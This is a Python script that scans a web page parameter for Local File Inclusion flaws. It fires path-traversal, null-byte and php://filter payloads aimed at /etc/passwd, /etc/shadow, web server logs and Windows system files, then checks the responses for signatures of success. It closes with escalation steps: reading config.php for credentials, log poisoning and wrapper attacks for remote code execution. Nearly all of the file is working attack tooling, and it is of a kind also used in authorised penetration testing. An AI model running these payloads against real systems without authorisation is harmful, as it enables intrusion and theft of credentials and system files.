#!/usr/bin/env python3
"""
LFI Scanner - Test for Local File Inclusion vulnerabilities
"""
import requests
import argparse
import urllib.parse

# Disable SSL warnings
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# LFI payloads for different OS
LFI_PAYLOADS = {
    'linux': [
        '/etc/passwd',
        '/etc/shadow',
        '/etc/hosts',
        '/etc/group',
        '/proc/self/environ',
        '/proc/version',
        '/etc/issue',
        '/etc/motd',
        '/var/log/apache2/access.log',
        '/var/log/apache/access.log',
        '/var/log/nginx/access.log',
        '../../../../etc/passwd',
        '../../../etc/passwd',
        '../../etc/passwd',
        '../etc/passwd',
        '....//....//....//etc/passwd',
        '/etc/passwd%00',
        '/etc/passwd%00.jpg',
        'php://filter/convert.base64-encode/resource=/etc/passwd',
        'php://filter/read=string.rot13/resource=/etc/passwd',
    ],
    'windows': [
        '/windows/win.ini',
        'C:/windows/win.ini',
        'C:\\windows\\win.ini',
        '/windows/system32/drivers/etc/hosts',
        'C:/windows/system32/drivers/etc/hosts',
        '../../../../windows/win.ini',
        '../../../windows/win.ini',
        '../../windows/win.ini',
        '../windows/win.ini',
        'C:/boot.ini',
        '/boot.ini',
        'php://filter/convert.base64-encode/resource=C:/windows/win.ini'
    ]
}

# Signatures to detect successful LFI
SIGNATURES = {
    '/etc/passwd': ['root:', 'bin:', 'daemon:'],
    '/etc/shadow': ['root:', '$6$', '$1$'],
    '/etc/hosts': ['127.0.0.1', 'localhost'],
    'win.ini': ['[fonts]', '[extensions]', '[mci extensions]'],
    'boot.ini': ['[boot loader]', '[operating systems]'],
    'apache': ['GET ', 'POST ', 'HTTP/'],
    'nginx': ['GET ', 'POST ', 'HTTP/'],
    'php://filter': ['PD9waHA', 'base64']  # Base64 encoded PHP
}

def test_lfi(url: str, param: str, payload: str) -> dict:
    """Test a single LFI payload"""
    test_url = url.replace(f"{param}=", f"{param}={urllib.parse.quote(payload)}")
    
    try:
        response = requests.get(test_url, timeout=10, verify=False)
        content = response.text
        
        # Check for signatures
        for file_pattern, sigs in SIGNATURES.items():
            if any(keyword in payload for keyword in [file_pattern]):
                if any(sig in content for sig in sigs):
                    return {
                        'payload': payload,
                        'vulnerable': True,
                        'matched': file_pattern,
                        'snippet': content[:200]
                    }
        
        return None
        
    except Exception as e:
        return None

def main():
    parser = argparse.ArgumentParser(description="Local File Inclusion Scanner")
    parser.add_argument("url", help="Target URL with parameter (e.g., http://site.com/page?file=index.php)")
    parser.add_argument("--param", help="Parameter to test (default: auto-detect)")
    parser.add_argument("--os", choices=['linux', 'windows', 'all'], default='all', 
                       help="Target OS")
    
    args = parser.parse_args()
    
    # Detect parameter
    if args.param:
        param = args.param
    else:
        if '?' in args.url and '=' in args.url:
            query = urllib.parse.urlparse(args.url).query
            param = query.split('=')[0]
        else:
            print("[!] Could not detect parameter. Please specify with --param")
            return
    
    # Select payloads
    if args.os == 'all':
        payloads = LFI_PAYLOADS['linux'] + LFI_PAYLOADS['windows']
    else:
        payloads = LFI_PAYLOADS[args.os]
    
    print("[*] Local File Inclusion Scanner")
    print(f"[*] Target: {args.url}")
    print(f"[*] Parameter: {param}")
    print(f"[*] OS: {args.os}")
    print(f"[*] Testing {len(payloads)} payloads...\n")
    
    vulnerabilities = []
    
    for i, payload in enumerate(payloads, 1):
        print(f"[>] Testing {i}/{len(payloads)}: {payload[:40]}...", end='\r')
        
        result = test_lfi(args.url, param, payload)
        
        if result and result['vulnerable']:
            vulnerabilities.append(result)
            print(f"\n[!] VULNERABILITY FOUND!")
            print(f"    Payload: {result['payload']}")
            print(f"    Matched: {result['matched']}")
            print(f"    Preview: {result['snippet'][:100]}...")
            print()
    
    # Summary
    print("\n" + "=" * 60)
    if vulnerabilities:
        print(f"[!!!] Found {len(vulnerabilities)} LFI vulnerabilities!")
        print("\nSuccessful payloads:")
        for vuln in vulnerabilities:
            print(f"  - {vuln['payload']}")
        
        print("\n[*] Next Steps:")
        print("    1. Try reading sensitive files:")
        print("       - /etc/passwd (user enumeration)")
        print("       - /var/www/html/config.php (credentials)")
        print("       - /proc/self/environ (RCE via user-agent)")
        print("    2. Try log poisoning for RCE")
        print("    3. Try wrapper attacks (php://input, data://)")
    else:
        print("[+] No LFI vulnerabilities detected")
        print("[*] Manual testing still recommended")
    print("=" * 60)

if __name__ == "__main__":
    main()
